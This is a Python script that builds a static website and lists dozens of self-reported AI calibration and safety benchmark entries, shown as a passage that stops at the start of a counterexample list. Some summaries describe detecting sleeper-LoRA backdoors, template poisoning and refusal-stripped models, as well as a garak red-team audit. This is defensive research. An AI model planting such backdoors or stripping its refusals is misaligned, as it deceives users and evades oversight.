#!/usr/bin/env python3
"""Build the official GEM-47 & GEM Studio website (nuclide-research.com): Adapt, Advance, Surpass.

Pure Python 3 standard library. Generates all 3 static HTML routes, `sitemap.xml`, `robots.txt`,
`llms.txt`, and `llms-full.txt` using the v52-editorial Obsidian Dark design system:
  - Unified Obsidian Dark (#0B0B0D / #14161D / #F8F9FA) with Rule-of-3 Blue / Black / Pink identity
  - Unified 5-tab navigation (Home | GEM-47 | GEM Studio | Security | Research) rendered across /, /gem/, and /research/
  - 100% Made-Inside-GEM visual canon (23 native PyCairo charts, WordCharts, Artline diagrams, and live GEM captures)
  - Strict CSP (zero inline styles or scripts), zero external CDNs, zero items for sale,
    zero U+2014 em dashes, zero legacy OS lineage leaks, and all 7 constitutional invariants.
"""

from __future__ import annotations

import argparse
import datetime
import html
import json
from pathlib import Path
import sys

TOOLS_DIR = Path(__file__).resolve().parent
if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))

REPO_ROOT = TOOLS_DIR.parent
LIVE_BASE = "https://nuclide-research.com"
CANON_WWW = "https://www.nuclide-research.com"
PAPERS_HUB = "https://papers.nuclide-research.com"
BUY_PORTAL = "https://buy.nuclide-research.com"
SAMPLE_AUDIT_PDF = f"{BUY_PORTAL}/sample-audit-report.pdf"
SAMPLE_AUDIT_SARIF = f"{BUY_PORTAL}/sample-audit-findings.sarif.json"
SAMPLE_AUDIT_SHA384 = f"{BUY_PORTAL}/SHA384SUMS.sample-audit.txt"
INDEXNOW_KEY = "nuclide-indexnow-2026-4a9c7e1b8f0d"
CONTACT_NICHOLAS = "nicholas@nuclide-research.com"

OMR_REPO = "https://github.com/Nicholas-Michael-Kloster/Operational-Metacognition-Research"
GEM_REPO = "https://github.com/Nicholas-Michael-Kloster/LLM-Research-Dashboard"
PAPER_REPO = "https://github.com/Nicholas-Michael-Kloster/conformal-llm-routing"
SITE_REPO = "https://github.com/Nicholas-Michael-Kloster/nuclide-research.com"
HF_ORG = "https://huggingface.co/Frontal-Lobe"
HF_EVALS = "https://huggingface.co/datasets/Frontal-Lobe/operational-metacognition-evals"
HF_LORA = "https://huggingface.co/Frontal-Lobe/gem-tinyllama-1.1b-overrefusal-cure-gguf"
HF_BICAMERAL_LORA = "https://huggingface.co/Frontal-Lobe/bicameral-os-qwen25-05b-lora"
BICAMERAL_PAPER_REPO = "https://github.com/Nicholas-Michael-Kloster/bicameral-llm-os"
PAPER_PDF_URL = f"{OMR_REPO}/blob/main/paper/paper.pdf"
GEM_RELEASES = f"{GEM_REPO}/releases"
GEM_DL = f"{GEM_REPO}/releases/latest/download"

AI_CRAWLER_AGENTS = (
    "OAI-SearchBot",
    "GPTBot",
    "ChatGPT-User",
    "ClaudeBot",
    "Claude-SearchBot",
    "PerplexityBot",
    "Google-Extended",
    "Googlebot",
    "Applebot-Extended",
)

CONSTITUTIONAL = (
    "advisory_only=True; clinical_action_authorized=False; cure_claim=False; "
    "wet_lab_validation_required=True; sentience_claimed=False; "
    "zoe_clone_claimed=False; l5_agi_qualified=False"
)
REPO_CSP = (
    "default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; "
    "media-src 'self'; font-src 'self' data:; object-src 'none'; base-uri 'self'; form-action 'self';"
)

NAV_ITEMS = [
    ("home", "GEM"),
    ("gem", "Features"),
    ("research", "Benchmarks"),
]

ROUTE_WAYFINDER = [
    ("home", "GEM"),
    ("gem", "Features & Install"),
    ("research", "Benchmarks & Proofs"),
]

PAGES = [
    (
        "home",
        "index.html",
        "home",
        "Nuclide Research ||| · GEM: A Research Facility for AI and Human",
        "Adapt, Advance, Surpass. GEM is a shared lab for AI and you: a research facility for AI and human that promotes your AI assistant to Collaborator, Partner, Colleague, and Research Scientist across 36 native apps, GEM Browser, Lume voice, and 12 local models.",
    ),
    (
        "research",
        "research/index.html",
        "research",
        "GEM-47 & GEM Research Benchmarks · Nuclide Research |||",
        "Adapt, Advance, Surpass. 47 published papers, 160+ machine-checked proofs, 62 tested checkpoints (incl. US Federal NOAA, NASA SMD, ESA Sentinel-2, and TI EdgeAI), 39 SHA-384 sealed entries (001-039), and 42 logged counterexamples (F1-F42).",
    ),
    (
        "gem",
        "gem/index.html",
        "gem",
        "GEM-47 Appliances, GEM Studio & Security · Nuclide Research |||",
        "Adapt, Advance, Surpass. GEM-47 air-gapped AI appliances powered by GEM Core-47 (C47 < C64) alongside 36 native GEM Studio apps, 12 zero-swap local models, loopback voice AI, and 4-layer backdoor and quantization cliff verification.",
    ),
]

ENTRIES = [
    ("001", "Foundational Pre-Registration & 250-Question Arena Setup", "Dec 22, 2026", "foundations", "63/63 integrity tests; frozen tau = 0.12", "TIMELINE.md"),
    ("002", "Partial Identification & Honesty Standards", "Dec 22, 2026", "foundations", "0.0% blind-commit on Arms C and D", "RESEARCH_LOGBOOK.md"),
    ("003", "Out-of-Fold Venn-Abers & Platt Calibration", "Dec 22, 2026", "foundations", "ECE 0.215 -> 0.059 (5-fold OOF)", "RESEARCH_LOGBOOK.md"),
    ("004", "Four-Book Formal Verification Receipts (v2)", "Dec 22, 2026", "foundations", "Zero-residual SymPy proofs; Counterexamples F1-F3", "proofs/verify_four_book_upgrades_v2.py"),
    ("005", "Differential Entropy Audit & Scale-Invariance Bound", "Dec 22, 2026", "foundations", "Counterexample F4: h = -1.220 bits on gemma4:e2b", "proofs/verify_differential_entropy_upgrades_v3.py"),
    ("006", "Structural Jaccard Corroboration & Conformal Factuality", "Dec 22, 2026", "graphs", "|C(x)| = A_tau(p); claim F1 doubled across families", "RESEARCH_LOGBOOK.md"),
    ("007", "Architectural Mechanisms: Softcap, Sparse MoE & Transfer Entropy", "Dec 22, 2026", "foundations", "21.25x spike reduction; Counterexample F5 (c* = 12 ln 2)", "proofs/verify_entry007_softcap_and_moe_v4.py"),
    ("008", "Gustafson Boundary & 100x Shadow White-Box Tomography", "Dec 22, 2026", "foundations", "Theorem 1 gamma_ID = 0; 270M to 26B scale ladder", "proofs/verify_entry008_epistemic_re_tomography_v5.py"),
    ("009", "Protective Proxy Arena & Live BPE Word-Onset Gate", "Dec 22, 2026", "graphs", "41.95%-58.87% peer token cut; Counterexample F6", "proofs/verify_entry009_protective_proxy_v1.py"),
    ("010", "Dominator-Tree CLR Taint Firewall & Hawkes/CUSUM Multi-Turn Breaker", "Dec 22, 2026", "graphs", "-83.3% to -100.0% multi-turn snowballs; Counterexample F7", "proofs/verify_entry010_dominator_taint_and_aci_v1.py"),
    ("011", "Specialist vs. Generalist Routing & 0.658 ms WAL Cache", "Dec 22, 2026", "graphs", "0.658 ms SQLite WAL cache; 10/10 tamper blocks", "proofs/verify_entry011_v2_monograph_upgrades.py"),
    ("012", "Constellation Scorecard: 99% Blind X-Ray & First Steering Boundary", "Dec 22, 2026", "steering", "0.9901 AUROC; naive un-gated hints failed (93.1% -> 91.5%)", "proofs/verify_entry012_google_steering_v1.py"),
    ("013", "Breaking Three Walls: Blind Readout, Stereo Claims & NO_TRADE Steering", "Dec 22, 2026", "steering", "0.9917 AUROC; Claim F1 0.602 -> 0.881; 26B 93.1% -> 96.2% (4:0)", "proofs/verify_bandpass_market_theorems_v1.py"),
    ("014", "The N = 300 Hard Landslide & Same-Family Negative Control", "Dec 23, 2026", "steering", "gemma4:26b 53.7% -> 70.7% (58:7, p = 4.27e-11) vs 9:10 control", "proofs/verify_entry014_power_and_notrade_v1.py"),
    ("015", "F8 Competence Weighting & Closed-Cloud Google Gemini Steering", "Dec 23, 2026", "steering", "gemini-3.5-flash-lite 86.7% -> 96.7% (10:1, p = 0.0117); F9 23.0x odds", "proofs/verify_entry015_cloud_tomography_and_f8_fix_v1.py"),
    ("016", "Zero-Lineage Transfer Across Five Rival Local Architectures", "Dec 23, 2026", "steering", "81:0 across 450 queries (Holm p <= 0.0015 each, 50% silent)", "proofs/verify_entry016_zero_lineage_transfer_v1.py"),
    ("017", "DeepSeek Cloud Steering (32:2 Combined) & Open-Ended Python Synthesis", "Dec 23, 2026", "steering", "deepseek-v4-pro 67.8% -> 90.0% (21:1, Holm p = 6.58e-5); N = 60 code", "proofs/verify_entry017_open_ended_code_steering_v1.py"),
    ("018", "Halbwachs Synchronous Reactive Verification & 6 -> 3 Bisimulation", "Dec 23, 2026", "graphs", "0 violations across 10 reachable pairs; 6 -> 3 quotient", "proofs/verify_synchronous_observer_bisimulation_v1.py"),
    ("019", "Edge Coprocessor Spillover (F10) & Embedding Polarity Tomography (F11)", "Dec 24, 2026", "benchmarks", "14/14 FunctionGemma spillover blocked; EmbeddingGemma 0.9987 RAG vs F11", "evidence/entry019_small_models_v1.json"),
    ("020", "Offline Rank-8 LoRA Coprocessor for FunctionGemma 270M", "Dec 24, 2026", "benchmarks", "Held-out GEM-8 9/24 -> 23/24 (14:0, p = 0.000122); spillover 0/24", "evidence/entry020_functiongemma_lora_v1.json"),
    ("021", "Session Absorb IPC, Shared Pinning, F12 Fix & ALGOL-BNF/GBNF Lock", "Dec 24, 2026", "graphs", "Held-out GEM-8 24/24 (100.0%), 0/24 spillover; Zoe+GBNF 4/4", "evidence/entry021_live_coprocessor_fix_v3.json"),
    ("022", "TinyLlama Hallucination Autopsy, F13/F14, Mixed-F16 LoRA & 0-Peer Seismograph", "Dec 24, 2026", "benchmarks", "Mixed-F16 LoRA 12:0 solo (p = 0.000488); 0-Peer Seismograph 10/12; Full stack 24/24", "evidence/entry022_hallucination_autopsy_v1.json"),
    ("023", "Untouched External HF Cross-Model Eval: TruthfulQA (50) + MMLU (50)", "Dec 24, 2026", "benchmarks", "VPIN 0.9688 AUROC vs Nature SE 0.6917 & P(True) 0.7654; F15 & F16", "evidence/entry023_external_stamp_of_approval_v1.json"),
    ("024", "N = 200 Dense vs. Mamba-2 SSM Torture Test, LoRA v2 Cure & HF Hub Releases", "Dec 24, 2026", "benchmarks", "SSM M8 123/200 vs Placebo 113/200 (Holm p = 0.0381); LoRA v2 61/100 -> 0/100", "evidence/entry024_hard_torture_v1.json"),
    ("025", "Cross-Modal Tomography: Track A Voice ASR & Track B Non-Clinical Vision (N = 200 each)", "Dec 24, 2026", "benchmarks", "Audio VPIN 0.9588 AUROC (1.0000 phantom); Vision VPIN 0.7809 vs 0.4671 native (Holm p = 0.0020); F19-F22", "evidence/entry025_medical_vision_report_v1.json"),
    ("026", "Scientific, Government, Weather, Bioacoustics & Protein Tomography (15 Checkpoints, 1,100 Probes)", "Dec 24, 2026", "benchmarks", "Satellite VPIN 0.9991 (Holm p = 0.0020); ProtBERT 1-Phi_4 0.9992; MIT AST 0/30 traps; Chronos noise 0.8815; F23-F25", "evidence/entry026_scientific_tomography_report_v1.json"),
    ("027", "Untouched Non-MCQ Free-Form Benchmark: 50 GSM8K Math + 50 HumanEval Code (N = 100, 700 Runs, Check 5/5 Complete)", "Dec 25, 2026", "benchmarks", "VPIN 0.9182 AUROC (GSM8K 1.0000, HumanEval 0.8509, 3/4 Holm p = 0.0020) | Risk@70% 13.0%->1.4% | M7 93% vs M2 Placebo 86% (7:0, p = 0.0156) | F28", "evidence/entry027_non_mcq_freeform_report_v1.json"),
    ("028", "Texas Instruments EdgeAI ModelZoo Probability Tomography, INT8 Dyno & Verified Upstream Fixes (18 ONNX Models, 16/16 Repos)", "Dec 24, 2026", "benchmarks", "4/4 Holm p = 0.0020 | VPIN 0.9475 cls & 0.8752 det (+9.72 pts) | YOLO26s F1=0.626 (0/50 traps) | MobileNetV3 INT8 54.0%->79.0% (+25.0pp) | F26-F27", "docs/TEXAS_INSTRUMENTS_EDGEAI_DATALOG.md"),
    ("029", "Open-Weight Fine-Tune Backdoor & Supply-Chain Vetting Proof (gem-dashboard vet, 4 Candidates + 3 Base Peers = 336 Runs)", "Dec 25, 2026", "benchmarks", "3/4 Holm PASS | L1 Template Poison 11 CRIT (||dW||=0, 0 FP) | L3 Tool VPIN 1.0000 AUROC (9/9 unknown nonce) | L4 Firewall 61/61 (100%) | F29-F30", "evidence/entry029_openweight_backdoor_vetting_report_v1.json"),
    ("030", "Mid-Thought Abort Switch: Halbwachs Synchronous Preemption of Reasoning LLMs (280 Runs, Theorems 53-55)", "Dec 25, 2026", "benchmarks", "2/5 Holm PASS | Forced-Exit Phi_4 0.7899 vs <think> Fluency 0.5010 (p=0.0008, F32) | P4 cuts F31 11->3 (8:0, p=0.0234) @ 45.37% savings | 14B 61.1% savings", "evidence/entry030_mid_thought_preemption_report_v1.json"),
    ("031", "Causal Layer-Band Ablation & Differentiable Phi_4 Calibration LoRA (5 Arms x 150 MCQ = 750 Runs + 24 Traps, Theorems 56-58)", "Dec 25, 2026", "benchmarks", "0/4 Holm (Honest Falsification) | HF100 Brier -0.1301 (CI -0.247..-0.011), 0/150 over-refusal | F33 sharpness collapse (+0.0526->+0.0133) & F34 early fracture (0/16 traps)", "evidence/entry031_surgical_phi4_lora_report_v1.json"),
    ("032", "Cross-Family NVIDIA garak v0.18.0 Calibration (276 Attempts, 6 Models / 5 Vendors) & Live Gemini 4 Neon/Carbon Traces (34 SHA-384 Events)", "Dec 26, 2026", "benchmarks", "H32B.2 PASS (5/15 Holm p=4.0e-6: zoe-1 96.0% beats all 5 stock vendors: qwen3.5 70.0%, nemotron 56.0%, granite4 46.0%, gemma4 42.9%, ministral 41.2%; 0/276 empty; fc51e152 58/58 0 false blanks) | F35 3/5 inverted (0/5 >= 0.65)", "evidence/entry032_6model_garak_expansion_v1.json"),
    ("033", "Gemini Helium 4-Tier Observer-Effect & Human-Prompt Seismograph (52 Hosted + 22 Local Runs, Theorems 59-61)", "Dec 26, 2026", "benchmarks", "H33.3 PASS (+65.62 tok ambiguity surge, Holm p=0.0117, local VPIN 0.0231->0.8501) | T12 blind provenance 4/4 (0/4 length bias) | H33.1 non-monotone cliff (47.5/44.1/261.7/475.0, AUROC 1.0000) | H33.2 Observer Effect NULL (-32.95 tok, F36)", "evidence/entry033_helium_observer_effect_report_v1.json"),
    ("034", "Complete Gemini 4 Quartet Cross-Tier Tomography: Neon, Carbon, Helium & Hydrogen vs. 3 Local White-Box Peers (342 Runs, Theorems 62-64)", "Dec 26, 2026", "benchmarks", "4/4 families 24/24 blind ceiling (0 blind err vs 4B peers 45.8%-50.0%) | Same-lineage gemma4 1-Phi_4 beat zero-lineage 4/4 (+0.408/+0.383/+0.335/+0.240) | Carbon low=0 thk (F37a), Helium dip (F37b), BPE IM/IMP VPIN mismatch (F37c), 180s anchor clips (F37d)", "evidence/entry034_gemini4_quartet_report_v1.json"),
    ("035", "Hard-Boundary Gemini 4 Quartet Evaluation & Canonical BPE-Invariant VPIN (380 Runs, Theorems 65-67)", "Dec 27, 2026", "benchmarks", "VPIN_canon cured 4/4 F37c FPs (E034 AUROC 0.602->0.969, E-AURC -88.6%) & 40 Thm66 prefix collisions (E035 rho -0.373->+0.676, AUROC 0.516->0.968) | Carbon 21/32->31/32 (11:1, Holm p=0.0254; thk=0 5/16 vs thk>0 16/16); Neon/Helium/Hydrogen 32/32 | Thm63 4/4 Holm p<=0.0112 | F38a-d", "evidence/entry035_hard_boundary_report_v1.json"),
    ("036", "HF Open-Weight Behavioral Safety Attestation (gem-dashboard attest, 450 Runs, Theorems 68-70)", "Dec 27, 2026", "benchmarks", "Caught both real HF abliterated GGUFs (15:0, Holm p=0.000122) | VPIN_canon S_harm 0.904/0.995 vs S_benign 0.0003/0.0048 (p=6.76e-6) | Base-Free Peer AUROC 1.0000 ckpt / 0.9526 item | 3 Thm69 thin-margin flags | F39a-c", "evidence/entry036_hf_safety_attestation_report_v1.json"),
    ("037", "PTQ Calibration & Safety Cliffs Across Dense, Mamba-2 SSM & Edge PLE (gem-dashboard ptq-audit, 1,080 Runs, Theorems 71-73)", "Dec 27, 2026", "benchmarks", "4x floor spread: Granite4 SSM Q4_K_M (4b, 88.9% lead) | Gemma4 PLE Q8_0 (8b, 100% refusal masks 2b collapse) | Qwen2.5-3B f16 (16b) | H37.5 F39c 2->0 FPs | F40a-c", "evidence/entry037_ptq_calibration_report_v1.json"),
    ("038", "F40a/F40b PTQ Mitigation, Live Willow Cove Core-3 Silicon Audit, & Bounded RRR Sleep (Theorems 74-76, F41a-d)", "Dec 27, 2026", "benchmarks", "Base-free D_JS>=0.25 lifts F40a AUROC 0.7645->0.9538 (18/19 abrupt flips, Holm p=0.00018) | Pareto FP 3->0 (7/7) | Core-3 p99 0.381/0.385 us | RRR M=58 err@5 41.3%->10.0%", "evidence/entry038_f40_mitigation_report_v1.json"),
    ("039", "Mid-Sentence Chimera Splicing: Hybrid Mamba-2 SSM <-> Dense Transformer (200 GSM8K Runs, Theorems 77-79, F42a-d)", "Dec 29, 2026", "benchmarks", "SSM 76% -> Active/Rand 68% (1:5, H39.1 FALSIFIED) vs Dense 96% | Split-Brain Shock dPhi4=+0.1315 (p=0.0001) | kappa_wall=0.582x @ rho=9.8% | F42b Mid-Integer Guillotine 10/38 vs 1/38 (Fisher p=0.0067)", "evidence/entry039_chimera_splicing_report_v1.json"),
]

ENTRY_SUMMARIES: dict[str, str] = {
    "001": "Established pre-registration discipline, SHA-384 sealing, and the 250-question calibration and abstention benchmark harness.",
    "002": "Separated sampleable variance from irreducible identification floors and locked negative controls in git before evaluation.",
    "003": "Calibrated raw next-token probabilities across 250 items using 5-fold out-of-fold Venn-Abers and Platt scaling with zero test leakage.",
    "004": "Verified Lipschitz bandpass jump-variance suppression (F1), CFTP coalescence halting (F2), and Gustafson partial identification (F3).",
    "005": "Demonstrated coordinate-rescaling failure of differential entropy on live log-odds and verified dimensionless scale-invariant bounds.",
    "006": "Proved exact conformal set-size equivalence with Accessible Volume and fused cross-family structural Jaccard corroboration for free-form claims.",
    "007": "Proved exact float32 logit soft-cap ceiling saturation cutoff c* = 12 ln 2 and analyzed sparse MoE routing variance.",
    "008": "Proved raw target weights remain non-identifiable through API outputs while small shadow ladders forecast large-model uncertainty.",
    "009": "Built the OpenAI-compatible zoe-mode proxy with surgical 1-then-2 crux refereeing and documented BPE discourse-glue branching (F6).",
    "010": "Wired Cooper-Harvey-Kennedy immediate dominators and online ACI to quarantine multi-turn hallucination snowballs and exposed TDTE autocorrelation masking (F7).",
    "011": "Verified hash-chained SQLite WAL caching, tamper detection, and execution lock-in across specialist and generalist model ladders.",
    "012": "Small 1B-12B scouts predicted hidden 26B errors at 0.9901 AUROC while naive un-gated hints reduced 26B accuracy, motivating the NO_TRADE gate.",
    "013": "Dual-pass BandpassSlate (0.1265 ms) matched 186/200 blind 26B decisions, 3-family stereo broke fake-entity blindness (24:1), and NO_TRADE steering flipped 4:0.",
    "014": "Cross-family NO_TRADE steering gained +51 net items and cut Brier score 36.8% on N = 300 hard queries while same-family peers failed at 9:10; exposed F8.",
    "015": "Inverse-Brier weighting removed 6/6 F8 losses (Brier -66.2%); zero-logprob steering lifted closed cloud Gemini while exposing silent thoughts = 0 dropouts (F9).",
    "016": "Unchanged gate lifted Alibaba Qwen3 30B MoE (15:0), Mistral 8B (24:0), NVIDIA Mamba-2 4B SSM (18:0), Microsoft Phi-4 14B (12:0), and IBM Granite 3B (12:0).",
    "017": "Extended closed-cloud steering to 32:2 across two providers and evaluated EQ-15_code behavioral clustering on 598 Python sandbox assertions (gated witness 4:3 vs naive 2:7).",
    "018": "Verified four past-time safety observers (O1-O4), causality DAG acyclicity, and weak-bisimulation reduction C0_READY -> C1_ESCALATED -> C2_CONTAINED.",
    "019": "Blocked 100% of raw 270M function-call spillover (F10) and proved bi-encoder embeddings excel on topical RAG (0.9987 AUROC) yet fail polarity swaps (F11).",
    "020": "Shipped a 1.4 MB pure-NumPy rank-8 LoRA delta patching 72 Q8_0 tensors in 0.74 s locally with zero base weights redistributed.",
    "021": "Resolved llama.cpp SentencePiece prepend_scheme parity and FunctionGemma end-of-turn stop tag (F12), adding live micro-LoRA repair and single-instance session absorb.",
    "022": "Introduced Prompt-Subtracted Novel Jaccard (F13), 0-Peer Perturbation Seismograph, 22-Layer Logit Lens autopsy, and mixed Q4_0+F16 GGUF patching fixing Q4_0 LoRA erasure (F14).",
    "023": "Pre-registered zero-author-item Hugging Face evaluation beating 7 SOTA detectors, lifting TinyLlama 20:4 (Holm p = 0.0093) and exposing TruthfulQA Placebo Mirage (F15) and myth blindness (F16).",
    "024": "Zero-overlap MMLU-Pro + Fresh TruthfulQA + ARC-Challenge test: VPIN hit 0.9119 Dense / 0.9359 SSM (1.0000 ARC-C), LoRA v2 eliminated false abstentions (p < 1e-18), and documented F17 & F18.",
    "025": "Evaluated 4 voice ASR models (24/30 Whisper silence phantoms) and 4 non-clinical vision architectures across 200 public MedMNIST/VQA scans (Cross-Family Vision VPIN 0.7809 AUROC, PubMedCLIP 9.0% blind guess vs MedGemma 91.5%); documented F19-F22.",
    "026": "Pre-registered 4-track tomography across ESA Sentinel-2, US Federal NOAA Coral ViT, Weather SigLIP, Chronos-T5 ERA5 forecasting, NASA SMD, ETH ClimateBERT, MIT AudioSet AST, and TU Munich ProtBERT vs ESM-2 (2,750 local inferences); documented F23-F25.",
    "027": "Pre-registered zero-author-item free-form math and executable Python benchmark (SHA-384 0823ddad...): zero-logprob Cross-Family VPIN beat Verbalized 1-P(True) (0.9182 vs 0.8594 AUROC, half the AURC) and M7 NO_TRADE lifted ministral-3:8b 87 -> 93/100 while staying 86% silent (7:0 vs M2 Placebo, p = 0.0156); logged high-ceiling power limit as F28.",
    "028": "Pre-registered 3-track ONNX audit across 10 official TexasInstruments HF EdgeAI repos (16/16 cataloged, 4,500 primary + 3,000+ fix runs): 4/4 Holm-Bonferroni PASS, MobileNetV3 per-channel INT8 +25.0 pp recovery, RT-DETRv2 dead-camera phantoms cut 26/50 -> 0/50, and 3 upstream bugs verified in TexasInstruments/YOLOX-Detection.",
    "029": "Pre-registered 4-layer supply-chain vetting proof (SHA-384 a1075d60..., 336 live local runs across clean base, benign rank-8 LoRA, sandboxed rank-8 sleeper LoRA with inert RFC 2606 .invalid canary, zero-weight GGUF template poison, plus TinyLlama Q4_0->F16 check and 3 zero-lineage trusted base peers): Layer 1 caught zero-weight template poison at 0 tokens (11 CRIT, 0 benign FP), Layer 3 Cross-Family Tool VPIN hit 1.0000 AUROC on all 4 models (9/9 unknown secret nonce caught, 0/107 benign FP), and Layer 4 Dominator CLR Firewall blocked 61/61 (100%) unauthorized shell calls; honestly logged F29 (SVD overlap) and F30 (unknown-nonce pre-deploy blind spot).",
    "030": "Pre-registered Halbwachs 5->3 synchronous mid-thought preemption study (SHA-384 d8d4c034..., 180 Track A/B + 60 Track C + 16 deepseek-r1:14b + 24 live CPU wall-clock runs; SymPy Theorems 53-55 zero residual). Forced-exit Phi_4 beat <think> prose fluency by +28.89 AUROC pts (0.7899 vs 0.5010, Holm p = 0.0008, F32), P4 cross-family VPIN cut F31 wrong early commits 11 -> 3 (8:0, Holm p = 0.0234) at 45.37% token savings, and 14B zero-retuning transfer saved 61.09% tokens, while honestly logging pooled -8.89 pp accuracy trade-off and CPU re-prefill wall-clock limit.",
    "031": "Pre-registered 5-arm causal layer-band ablation on tinyllama:1.1b (SHA-384 e718d577..., SEED = 20261231, 750 untouched HF MCQ runs + 24 traps, 24 F16 tensors = 50% of Entry 024 budget) plus 3 zero-residual SymPy proofs (Theorems 56-58, PyTorch float64 parity 2.776e-17). All 4 primary hypotheses were honestly falsified (0/4 Holm): Arm 4 lowered HF100 Brier -0.1301 (CI [-0.2466, -0.0109]) with 0/150 over-refusal and 1.0000 F16 cosine retention, yet flattened both right and wrong logits (Phi_4 gap +0.0526 -> +0.0133, F33), while Early L0..L5 fractured accuracy (-7 pp, 0/16 traps, F34), Mid L8..L13 inverted Fresh50 AUROC (0.3683), and 6 late layers fell below TinyLlama's refusal capacity floor (2/16 vs Entry 024's 12-layer 16/16).",
    "032": "Pre-registered 6-model / 5-vendor NVIDIA garak v0.18.0 audit (Entry 032 SHA-384 0a06f73c... + Entry 032B expansion SHA-384 9f06feca..., SEED = 20261230, 276 completed attempts, 0 empty responses, 3 logged 360s CPU timeouts; fc51e152 replay 58/58 with 0 false-defended blanks and 42/42 cross-day test-retest parity) paired with 34 SHA-384 events tracing live Gemini 4 Neon and Carbon thinking-token trajectories beside 3 local white-box peers (SHA-384 90f680d2...). H32B.2 passed Holm-Bonferroni (5/15 pairs significant, min p = 4.0e-6): zoe-1/gemma4:e4b (96.0%) beat all five stock vendor families (gemma4 42.9% 23:0, ministral-3:8b 41.2% 20:0, granite4:3b 46.0% 23:1, nemotron-3 56.0% 17:0, qwen3.5 70.0% 14:1). Live Gemini 4 Neon surged 39.2x (152 -> 5,955 thinking tokens) on AGY-TRAP-02 converging within 0.4% of Carbon medium (5,930) under strict P15.2 boundaries (gamma_id_weights=0, logprobs_available=false, hidden_cot_text_exposed=false). Replicated F35 across 5 stock vendors (3/5 inverted < 0.50: granite4 0.3382, nemotron-3 0.3506, gemma4 0.4722; 0/5 >= 0.65; 5-family VPIN mean 0.4729).",
    "033": "Pre-registered 4-tier Gemini Helium continuous-thread Observer-Effect study (SHA-384 39256508..., SEED = 20261233, 52 hosted Helium turns + 22 local white-box Ollama runs + SymPy Theorems 59-61 verified to 0 residual, strict P15.2 boundary gamma_id_weights=0, logprobs_available=false, hidden_cot_text_exposed=false). H33.3 passed Holm-Bonferroni (p=0.0117): 5-char ambiguous prompts surged per-turn thinking +65.62 tok above clear affect, predicted at $0.00 by local Cross-Family VPIN jumping 36.8x (0.0231 -> 0.8501). T12 zero-scrollback blind provenance hit 4/4 (100%, 0/4 length bias, T12 thinking 236 -> 399 -> 797 -> 3,102 tok). Honestly logged F36: non-monotonic Low->Medium step cliff (47.5 vs 44.1 -> High 261.7 -> XHigh 475.0, Low vs XHigh AUROC 1.0000) and NULL Observer Effect (-32.95 tok, p=0.2901) once cumulative --resume session counters are first-differenced.",
    "034": "Pre-registered complete Gemini 4 Quartet evaluation (SHA-384 11acdec9..., SEED = 20261234, 264 isolated hosted turns across Neon, Carbon, Helium, and Hydrogen + 78 local white-box Ollama runs + SymPy Theorems 62-64 verified to 0 residual, strict P15.2 boundary gamma_id_weights=0, logprobs_available=false, hidden_cot_text_exposed=false). All four families saturated blind N=24 at 24/24 (100%) while local 4B peers scored 45.8%-50.0%; same-lineage gemma4:e4b 1-Phi_4 beat zero-lineage mean on 4/4 families (+0.408/+0.383/+0.335/+0.240; Hydrogen convex blend +0.431); honestly logged ceiling-saturated undefined AUROC and F37a-d (Carbon low 0 thk, Helium GSM8K-041 dip, BPE IM/IMP VPIN mismatch, and 180s AGY-TRAP-02 anchor clips).",
    "035": "Pre-registered Hard-Boundary evaluation (SHA-384 9709e53f..., SEED = 20261235, N=32 disjoint blind items across 4 strata x 8, 284 isolated hosted Gemini 4 Quartet turns + 96 local multi-token white-box probes, 0 timeouts, 0 tool calls, SymPy Theorems 65-67 verified to 0 residual, strict P15.2 gamma_id_weights=0). Canonical BPE-invariant VPIN_canon eliminated 4/4 F37c false alarms (E034 AUROC 0.602 -> 0.969, E-AURC -88.6%) and recovered 40 dual prefix-collision pairs (E035 rho -0.373 -> +0.676, AUROC 0.516 -> 0.968). Carbon de-saturated Low 21/32 (65.6%) -> High 31/32 (96.9%, 11:1, Holm p = 0.0254; thk=0 5/16 vs thk>0 16/16), while Neon, Helium, and Hydrogen hit 32/32; Theorem 63 predicted hosted thinking on 4/4 families (Holm p <= 0.0112); honestly logged F38a-d.",
    "036": "Pre-registered 10-model x 45-probe = 450 white-box attestation study (SHA-384 4ae493c7..., SEED = 20261236, SymPy Theorems 68-70 zero residual, 0 raw S_harm text stored, zero_backdoor_guarantee=False). Caught both real public HF abliterated GGUFs (gemma2-2b & Qwen3.5-4B: 15:0 refusal collapse, Holm p=0.000122, 14/15 benign intact) with S_harm VPIN_canon 0.904/0.995 vs S_benign 0.0003/0.0048 (p=6.76e-6) and base-free zero-lineage peer AUROC 1.0000 ckpt / 0.9526 item; logged 3 Theorem 69 thin-margin refusals and F39a-c.",
    "037": "Pre-registered 18-checkpoint x 60-probe = 1,080 PTQ study (SHA-384 cd9719cf..., SEED = 20261237, Theorems 71-73 zero residual, 0 raw S_harm stored). Proved 4x safe-bit floor spread (Granite4 SSM 4b, Gemma4 PLE 8b, Qwen2.5-3B 16b), monotone VPIN degradation (rho=-0.9429/-1.0/-1.0), H37.5 F39c fix (2->0 Modelfile FPs), and F40a-c.",
    "038": "Pre-registered Entry 038 (SHA-384 99fe7b54..., SEED = 20261238, Theorems 74-76 zero residual = 76 cumulative OMR proofs, Check 16/16). Solves F40a abrupt flips with base-free peer D_JS (AUROC 0.9538, 18/19 caught) and F40b collapsed refusers with Joint Pareto gating (3->0 FP), proves <0.4 us Core-3 C99 isolation under 64 MiB DRAM load, and cuts 500-cycle RRR memory error propagation 4.1x (41.3%->10.0%) while logging F41a-d.",
    "039": "Pre-registered Entry 039 (SHA-384 4aa116b6..., SEED = 20261239, Theorems 77-79 zero residual = 79 cumulative OMR proofs, Check 17/17). Across 200 multi-sentence GSM8K trajectories, fixed k=3 cross-species splicing cut wall-clock 41.8% vs Dense (kappa_wall=0.582x) yet dropped SSM accuracy 76%->68% (1:5, tying Random 6:6), proving Split-Brain Continuation Shock (+0.1315 Phi_4, p=0.0001), 88.2% lexical-prose hijacking (F42d), and the F42b Mid-Integer Guillotine (10/38 vs 1/38 broken, Fisher p=0.0067).",
}

ENTRY_BENCH_TAB: dict[str, str] = {
    "039": "entry039",
    "037": "entry037",
    "038": "entry038",
    "036": "entry036",
    "034": "entry034",
    "035": "entry035",
    "033": "entry033",
    "032": "entry032",
    "031": "entry031",
    "030": "entry030",
    "029": "entry029",
    "028": "entry028",
    "027": "entry027",
    "026": "entry026",
    "025": "entry025b",
    "024": "entry024",
    "023": "entry023",
}

COUNTEREXAMPLES = [
